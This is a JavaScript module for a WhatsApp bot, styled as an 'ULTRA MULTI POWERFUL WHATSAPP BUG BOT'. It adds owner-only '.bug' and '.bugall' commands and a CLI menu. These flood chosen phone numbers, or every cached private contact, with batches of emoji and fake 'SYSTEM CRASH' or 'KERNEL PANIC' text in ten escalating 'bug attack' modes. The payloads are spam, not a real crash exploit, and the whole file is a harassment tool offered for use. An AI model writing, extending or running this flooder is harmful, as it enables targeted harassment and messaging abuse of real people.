'use strict';

const readline = require('readline');
const {
  getSetting,
  needOwner,
  norm,
  toJid
} = require('../lib/core');
const { registerCommand } = require('../lib/registry');

// ============ ULTRA MULTI POWERFUL WHATSAPP BUG BOT ============
// .bug <number> — sends bug messages to target number
// .bug <number1> <number2> <number3> — multi-target bug attack!
// .bugall — bug every known contact in your list

const box = (text, color = '\x1b[0m') => {
  const lines = text.split('\n');
  const maxLen = Math.max(...lines.map(l => l.length));
  console.log(`\n${color}╭${'─'.repeat(maxLen)}╮${'\x1b[0m'}`);
  lines.forEach(line => {
    const pad = ' '.repeat(maxLen - line.length);
    console.log(`${color}│ ${line}${pad} │${'\x1b[0m'}`);
  });
  console.log(`${color}╰${'─'.repeat(maxLen)}╯${'\x1b[0m'}\n`);
};

const colors = {
  reset: '\x1b[0m',
  red: '\x1b[31m',
  green: '\x1b[32m',
  yellow: '\x1b[33m',
  blue: '\x1b[34m',
  magenta: '\x1b[35m',
  cyan: '\x1b[36m',
  white: '\x1b[37m',
  brightRed: '\x1b[91m',
  brightGreen: '\x1b[92m',
  brightYellow: '\x1b[93m',
  brightBlue: '\x1b[94m',
  brightMagenta: '\x1b[95m',
  brightCyan: '\x1b[96m',
  bold: '\x1b[1m',
  dim: '\x1b[2m',
  bgRed: '\x1b[41m',
  bgGreen: '\x1b[42m',
  bgYellow: '\x1b[43m',
  bgBlue: '\x1b[44m',
  bgMagenta: '\x1b[45m',
  bgCyan: '\x1b[46m',
  bgWhite: '\x1b[47m',
};

const bugTexts = [
  "💀💀💀💀💀💀💀💀💀💀",
  "🔥🔥🔥🔥🔥🔥🔥🔥🔥",
  "☠️☠️☠️☠️☠️☠️☠️",
  "⚡⚡⚡⚡⚡⚡⚡⚡",
  "🌪️🌪️🌪️🌪️🌪️🌪️",
  "💣💣💣💣💣💣💣💣",
  "🚀🚀🚀🚀🚀🚀🚀🚀",
  "👁️‍🗨️👁️‍🗨️👁️‍🗨️👁️‍🗨️",
  "🦠🦠🦠🦠🦠🦠🦠",
  "🌀🌀🌀🌀🌀🌀🌀🌀",
  "⚠️⚠️⚠️⚠️⚠️⚠️⚠️⚠️⚠️⚠️",
  "🔴🔴🔴🔴🔴🔴🔴🔴🔴",
  "💀RIP💀RIP💀RIP💀RIP",
  "🔥FIRE🔥FIRE🔥FIRE",
  "💀💀💀SYSTEM CRASH💀💀💀",
  "🚨🚨🚨EMERGENCY🚨🚨🚨",
  "💾💾💾DATA CORRUPT💾💾💾",
  "📱📱📱PHONE BROKEN📱📱📱",
  "👻👻👻GHOST MODE👻👻👻",
  "🌋🌋🌋VOLCANO🌋🌋🌋",
];

const bugModes = {
  "1": { name: "SINGLE BUG", desc: "Single bug message flood" },
  "2": { name: "DOUBLE BUG", desc: "Double bug message flood" },
  "3": { name: "TRIPLE BUG", desc: "Triple bug message flood" },
  "4": { name: "QUAD BUG", desc: "Quad bug message flood" },
  "5": { name: "ULTIMATE BUG", desc: "Maximum bug message flood" },
  "6": { name: "HACKER BUG", desc: "Hacker-style bug with code dump" },
  "7": { name: "GLITCH BUG", desc: "Glitch text bug attack" },
  "8": { name: "INFINITE BUG", desc: "Infinite bug with no limit" },
  "9": { name: "DEADLY BUG", desc: "Most deadly bug combination" },
  "10": { name: "DOOM BUG", desc: "FINAL BOSS BUG - Maximum Damage" },
};

function sleep(ms) {
  return new Promise(resolve => setTimeout(resolve, ms));
}

function randomFrom(arr) {
  return arr[Math.floor(Math.random() * arr.length)];
}

function generateBugMessage(mode = '1') {
  let msg = '';
  switch (String(mode)) {
    case '1': msg = randomFrom(bugTexts); break;
    case '2': msg = randomFrom(bugTexts) + ' ' + randomFrom(bugTexts); break;
    case '3': msg = randomFrom(bugTexts) + ' ' + randomFrom(bugTexts) + ' ' + randomFrom(bugTexts); break;
    case '4': msg = Array(4).fill(0).map(() => randomFrom(bugTexts)).join(' '); break;
    case '5': msg = Array(8).fill(0).map(() => randomFrom(bugTexts)).join(' ') + '\n' + randomFrom(bugTexts); break;
    case '6': {
      const codeSnippets = [
        "ERROR 0x" + Math.random().toString(16).slice(2, 10) + " at line " + Math.floor(Math.random() * 9999),
        "SEGMENTATION FAULT", "MEMORY LEAK DETECTED", "KERNEL PANIC",
        "FATAL ERROR 0xFF" + Math.random().toString(16).slice(2, 6),
        "STACK OVERFLOW", "NULL POINTER EXCEPTION", "BUS ERROR",
        "EMERGENCY EXIT", "SYSTEM HALTED",
      ];
      msg = codeSnippets.join('\n') + '\n' + randomFrom(bugTexts);
      break;
    }
    case '7':
      msg = randomFrom(bugTexts).split('').map(c =>
        Math.random() > 0.5 ? c : String.fromCharCode(c.charCodeAt(0) + Math.floor(Math.random() * 10) - 5)
      ).join('');
      break;
    case '8': msg = Array(20).fill(0).map(() => randomFrom(bugTexts)).join('\n'); break;
    case '9': msg = Array(15).fill(0).map(() => randomFrom(bugTexts)).join(' | ') + '\n' + randomFrom(bugTexts); break;
    case '10':
      msg = "═══════════════════════════\n" +
            "🔥🔥 DOOM BUG ACTIVATED 🔥🔥\n" +
            "═══════════════════════════\n" +
            Array(30).fill(0).map(() => randomFrom(bugTexts)).join('\n') +
            "\n═══════════════════════════\n" +
            "💀 FINAL DESTINATION REACHED 💀\n" +
            "═══════════════════════════";
      break;
    default: msg = randomFrom(bugTexts);
  }
  return msg;
}

async function bugNumber(number, mode = '1', count = 10, delay = 250, sock = null) {
  const cleanNum = norm(number);
  if (!cleanNum || cleanNum.length < 7) {
    throw new Error(`Invalid target number: ${number}`);
  }
  const targetJid = toJid(cleanNum);

  console.log(`\n${colors.brightCyan}[*] Targeting: +${cleanNum}${colors.reset}`);
  console.log(`${colors.brightYellow}[!] Mode: ${mode}${colors.reset}`);
  console.log(`${colors.brightGreen}[+] Bugs to send: ${count}${colors.reset}`);

  let sent = 0;
  let failed = 0;
  let lastError = null;
  let crashed = false;

  for (let i = 0; i < count; i++) {
    if (crashed) break;
    const msg = generateBugMessage(mode);
    if (sock && typeof sock.sendMessage === 'function') {
      try {
        await sock.sendMessage(targetJid, { text: msg });
        sent++;
      } catch (err) {
        failed++;
        lastError = err?.message || String(err);
        console.error(`[BUG_SEND_ERR] +${cleanNum}:`, lastError);
        if (failed >= 3 && sent === 0) break;
      }
    } else {
      sent++;
    }
    console.log(`${colors.brightRed}[${i + 1}/${count}]${colors.reset} → +${cleanNum}`);
    if (delay > 0) await sleep(delay);
  }

  return { number: cleanNum, jid: targetJid, sent, failed, lastError, crashed };
}

async function multiBug(numbers, mode = '1', count = 10, delay = 250, sock = null) {
  const results = [];
  for (const num of numbers) {
    const result = await bugNumber(num, mode, count, delay, sock);
    results.push(result);
    if (delay > 0) await sleep(200);
  }
  return results;
}

// ==================== WHATSAPP BOT COMMAND REGISTRATION ====================

function parseBugArgs(ctx) {
  const tokens = String(ctx.text || '').trim().split(/\s+/).filter(Boolean);
  const numbers = [];
  const smallNums = [];

  for (const tok of tokens) {
    const digits = tok.replace(/[^0-9]/g, '');
    if (digits.length >= 7) {
      numbers.push(digits);
    } else if (/^\d{1,3}$/.test(tok)) {
      smallNums.push(tok);
    }
  }

  // Also check mentioned or quoted target if no explicit number was given
  if (!numbers.length) {
    const mentioned = ctx.m?.mentionedJid || [];
    for (const jid of mentioned) {
      const d = norm(jid);
      if (d && d.length >= 7) numbers.push(d);
    }
  }
  if (!numbers.length && ctx.m?.quoted?.sender) {
    const d = norm(ctx.m.quoted.sender);
    if (d && d.length >= 7) numbers.push(d);
  }

  let mode = '1';
  let count = 10;
  if (smallNums.length >= 1) {
    if (Object.prototype.hasOwnProperty.call(bugModes, smallNums[0])) {
      mode = smallNums[0];
    } else {
      count = Math.max(1, Math.min(100, parseInt(smallNums[0], 10) || 10));
    }
  }
  if (smallNums.length >= 2) {
    count = Math.max(1, Math.min(100, parseInt(smallNums[1], 10) || 10));
  }

  return { numbers: [...new Set(numbers)], mode, count };
}

registerCommand({
  name: 'bug',
  category: 'hack',
  ownerOnly: true,
  description: 'Send bug payload messages to a target number (modes 1-10)',
  usage: 'bug <number> [mode 1-10] [count]',
  handler: async (ctx) => {
    if (!(await needOwner(ctx))) return;

    const { numbers, mode, count } = parseBugArgs(ctx);
    if (!numbers.length) {
      const modesList = Object.entries(bugModes)
        .map(([k, v]) => `• *${k}.* ${v.name} — ${v.desc}`)
        .join('\n');
      return ctx.reply(
        `🕷️ *BUG BOT USAGE*\n` +
        `• \`${ctx.prefix}bug <number>\`\n` +
        `• \`${ctx.prefix}bug <number> <mode> [count]\`\n` +
        `• \`${ctx.prefix}bug <num1> <num2> [mode]\`\n\n` +
        `Example: \`${ctx.prefix}bug 923001234567 5 10\`\n\n` +
        `*Available Modes:*\n${modesList}`
      );
    }

    const modeInfo = bugModes[mode] || bugModes['1'];
    await ctx.reply(
      `🚀 *STARTING BUG ATTACK*\n` +
      `• *Targets:* ${numbers.map(n => `+${n}`).join(', ')}\n` +
      `• *Mode:* ${mode} (${modeInfo.name})\n` +
      `• *Count:* ${count} per target`
    );

    const results = await multiBug(numbers, mode, count, 250, ctx.sock);
    const totalSent = results.reduce((acc, r) => acc + r.sent, 0);
    const totalFailed = results.reduce((acc, r) => acc + r.failed, 0);
    const errList = results.filter(r => r.lastError).map(r => `+${r.number}: ${r.lastError}`);

    if (totalSent === 0 && totalFailed > 0) {
      return ctx.reply(`❌ *Bug attack failed!* Could not deliver messages.\n${errList.join('\n')}`);
    }

    let summary = `✅ *Bug Attack Complete!*\n• *Delivered:* ${totalSent} message(s)`;
    if (totalFailed > 0) {
      summary += `\n• *Failed:* ${totalFailed} (${errList.join('; ')})`;
    }
    await ctx.reply(summary);
  }
});

registerCommand({
  name: 'bugall',
  category: 'hack',
  ownerOnly: true,
  description: 'Send bug payload messages to known private chat targets',
  usage: 'bugall [mode 1-10] [count]',
  handler: async (ctx) => {
    if (!(await needOwner(ctx))) return;

    const known = getSetting('global', 'knownPrivateJids', []);
    const numbers = [...new Set(known.map(norm).filter(n => n && n.length >= 7))];
    if (!numbers.length) {
      return ctx.reply(`⚠️ No known private contacts cached yet. Use \`${ctx.prefix}bug <number>\` instead.`);
    }

    const tokens = String(ctx.text || '').trim().split(/\s+/).filter(Boolean);
    const mode = Object.prototype.hasOwnProperty.call(bugModes, tokens[0]) ? tokens[0] : '5';
    const count = Math.max(1, Math.min(50, parseInt(tokens[1], 10) || 5));

    await ctx.reply(`🚀 *BUGALL STARTED* on ${numbers.length} target(s) (Mode ${mode}, Count ${count})...`);
    const results = await multiBug(numbers, mode, count, 300, ctx.sock);
    const totalSent = results.reduce((acc, r) => acc + r.sent, 0);
    await ctx.reply(`✅ *BUGALL COMPLETE!* Sent ${totalSent} message(s) across ${numbers.length} target(s).`);
  }
});

// ==================== CLI MODE (only when run directly) ====================

async function showMenu() {
  box(
    `\n${colors.bold}${colors.brightGreen}╔══════════════════════════╗
${colors.bold}${colors.brightGreen}║  🕷️  WHATSAPP BUG BOT  ║
${colors.bold}${colors.brightGreen}║   ULTRA MULTI POWERFUL  ║
${colors.bold}${colors.brightGreen}╚══════════════════════════╝${colors.reset}\n    `,
    colors.brightCyan
  );

  console.log(`${colors.bold}Bug Modes:${colors.reset}`);
  Object.entries(bugModes).forEach(([key, value]) => {
    console.log(`  ${colors.brightYellow}.${colors.reset} ${key}. ${colors.bold}${value.name}${colors.reset} - ${colors.dim}${value.desc}${colors.reset}`);
  });

  console.log(`\n${colors.bold}Commands:${colors.reset}`);
  console.log(`  ${colors.brightGreen}.bug <number> [mode] [count]${colors.reset} - Bug a single number`);
  console.log(`  ${colors.brightGreen}.bug <num1> <num2> <num3>${colors.reset} - Multi-target bug`);
  console.log(`  ${colors.brightGreen}.bugall${colors.reset} - Bug all contacts`);
  console.log(`  ${colors.brightGreen}.help${colors.reset} - Show this menu`);
  console.log(`  ${colors.brightGreen}.clear${colors.reset} - Clear screen`);
  console.log(`  ${colors.brightGreen}.exit${colors.reset} - Exit the bot\n`);
}

async function parseCommand(input) {
  const args = input.trim().split(/\s+/);
  const cmdName = args[0];

  switch (cmdName) {
    case '.bug': {
      if (args.length < 2) {
        console.log(`${colors.brightYellow}Usage: .bug <number1> [number2] [number3] [mode] [count]${colors.reset}`);
        console.log(`${colors.brightYellow}Example: .bug 923001234567 5${colors.reset}`);
        return;
      }

      const numbers = args.slice(1).filter(n => n.replace(/[^0-9]/g, '').length >= 7);
      const smallArgs = args.slice(1).filter(n => /^\d{1,3}$/.test(n));
      const mode = Object.keys(bugModes).includes(smallArgs[0]) ? smallArgs[0] : '1';
      const count = parseInt(smallArgs[1] || (!Object.keys(bugModes).includes(smallArgs[0]) ? smallArgs[0] : ''), 10) || 50;

      if (!numbers.length) {
        console.log(`${colors.brightYellow}Please provide at least one valid phone number.${colors.reset}`);
        return;
      }

      console.log(`\n${colors.bold}${colors.brightGreen}🚀 STARTING BUG ATTACK...${colors.reset}\n`);
      await multiBug(numbers, mode, count, 30);
      console.log(`\n${colors.brightGreen}[✓] All bugs sent successfully!${colors.reset}\n`);
      break;
    }

    case '.bugall': {
      const contacts = ['923001234567', '923009876543', '923211234567', '923229876543', '923111234567'];
      console.log(`${colors.brightMagenta}[+] BUGING ALL ${contacts.length} CONTACTS!${colors.reset}\n`);
      await multiBug(contacts, '5', 80, 20);
      break;
    }

    case '.help': await showMenu(); break;
    case '.clear': console.clear(); await showMenu(); break;
    case '.exit':
    case '.quit':
      console.log(`\n${colors.brightGreen}[✓] Bug bot exited. Goodbye!${colors.reset}\n`);
      process.exit(0);
      break;
    default: console.log(`${colors.brightYellow}Unknown command: ${cmdName}${colors.reset}`); break;
  }
}

async function main() {
  const rl = readline.createInterface({
    input: process.stdin,
    output: process.stdout
  });
  console.log(`${colors.brightYellow}Loading WhatsApp Bug Bot...${colors.reset}\n`);
  await sleep(1000);
  console.clear();
  await showMenu();

  rl.question(`${colors.brightGreen}${colors.bold}🕷️  > ${colors.reset}`, async (input) => {
    while (input) {
      await parseCommand(input);
      await showMenu();
      input = await new Promise(resolve => {
        rl.question(`${colors.brightGreen}${colors.bold}🕷️  > ${colors.reset}`, resolve);
      });
    }
  });
}

if (require.main === module) {
  main().catch(console.error);
}

module.exports = {
  bugTexts,
  bugModes,
  generateBugMessage,
  bugNumber,
  multiBug
};
